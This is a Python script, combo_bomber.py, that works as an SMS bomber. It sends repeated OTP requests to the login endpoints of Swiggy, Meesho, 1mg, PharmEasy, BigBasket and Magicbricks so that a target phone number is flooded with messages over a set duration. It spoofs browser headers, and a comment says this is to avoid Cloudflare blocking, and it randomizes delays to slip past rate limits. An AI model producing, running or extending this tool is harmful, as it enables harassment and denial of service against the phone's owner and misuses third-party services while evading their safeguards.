# combo_bomber.py
import asyncio
import random
import time
import aiohttp

class ComboBomber:
    def __init__(self, accounts: dict):
        self.accounts = accounts
        self.session = None
        self.jobs = {}

    async def start(self):
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10),
            connector=aiohttp.TCPConnector(ssl=False),
        )

    async def stop(self):
        if self.session:
            await self.session.close()

    # Fake Browser Headers taaki Cloudflare block na kare
    def _get_headers(self, url):
        return {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "en-US,en;q=0.9",
            "Origin": url.split('/')[0] + "//" + url.split('/')[2],
            "Referer": url.split('/')[0] + "//" + url.split('/')[2] + "/",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-site"
        }

    async def _request(self, name, url, payload):
        headers = self._get_headers(url)
        try:
            async with self.session.post(url, json=payload, headers=headers) as r:
                if r.status in (200, 201):
                    print(f"[{name}] SUCCESS: 200 OK")
                    return True
                else:
                    print(f"[{name}] BLOCKED: {r.status}")
                    return False
        except Exception as e:
            print(f"[{name}] ERROR: {str(e)}")
            return False

    async def _swiggy(self, phone):
        return await self._request("swiggy", "https://www.swiggy.com/dapi/auth/sms-otp", {"mobile": phone})

    async def _meesho(self, phone):
        return await self._request("meesho", "https://meesho.com/api/v1/otp/send", {"phone": phone})

    async def _1mg(self, phone):
        return await self._request("1mg", "https://www.1mg.com/api/v1/otp/send", {"phone": phone})

    async def _pharmeasy(self, phone):
        return await self._request("pharmeasy", "https://pharmeasy.in/api/auth/send-otp", {"phone": phone})

    async def _bigbasket(self, phone):
        return await self._request("bigbasket", "https://www.bigbasket.com/auth/otp/", {"phone": phone})

    async def _magicbricks(self, phone):
        return await self._request("magicbricks", "https://www.magicbricks.com/api/v1/otp/send", {"phone": phone})

    async def fire_round(self, phone: str) -> dict:
        results = {"sms_ok": 0}
        endpoints = [
            ("swiggy", self._swiggy),
            ("meesho", self._meesho),
            ("1mg", self._1mg),
            ("pharmeasy", self._pharmeasy),
            ("bigbasket", self._bigbasket),
            ("magicbricks", self._magicbricks),
        ]
        random.shuffle(endpoints)
        
        for name, fn in endpoints:
            try:
                ok = await fn(phone)
                if ok: results["sms_ok"] += 1
            except Exception:
                pass
            await asyncio.sleep(random.uniform(0.5, 1.5))
        return results

    async def bomb_timed(self, phone: str, duration: int, job_id: str, round_gap: float = 5.0, on_tick=None):
        start_time = time.time()
        end_time = start_time + duration
        self.jobs[job_id] = {"phone": phone, "start": start_time, "end": end_time, "duration": duration, "rounds": 0, "sms_total": 0, "stop": False}

        while time.time() < end_time and not self.jobs[job_id]["stop"]:
            result = await self.fire_round(phone)
            self.jobs[job_id]["rounds"] += 1
            self.jobs[job_id]["sms_total"] += result["sms_ok"]

            if on_tick:
                remaining = int(end_time - time.time())
                await on_tick(self.jobs[job_id], remaining, result)

            sleep_until = min(time.time() + round_gap + random.uniform(1.0, 3.0), end_time)
            while time.time() < sleep_until:
                if self.jobs[job_id]["stop"]: break
                await asyncio.sleep(0.5)

        final = self.jobs.pop(job_id)
        return {"rounds": final["rounds"], "voice_calls": 0, "sms_otps": final["sms_total"], "duration_actual": int(time.time() - start_time)}

    def stop(self, job_id):
        if job_id in self.jobs:
            self.jobs[job_id]["stop"] = True
            return True
        return False

    def status(self, job_id):
        j = self.jobs.get(job_id)
        if not j: return None
        return {"rounds": j["rounds"], "voice_total": 0, "sms_total": j["sms_total"], "remaining": max(0, int(j["end"] - time.time())), "elapsed": int(time.time() - j["start"]), "duration": j["duration"]}
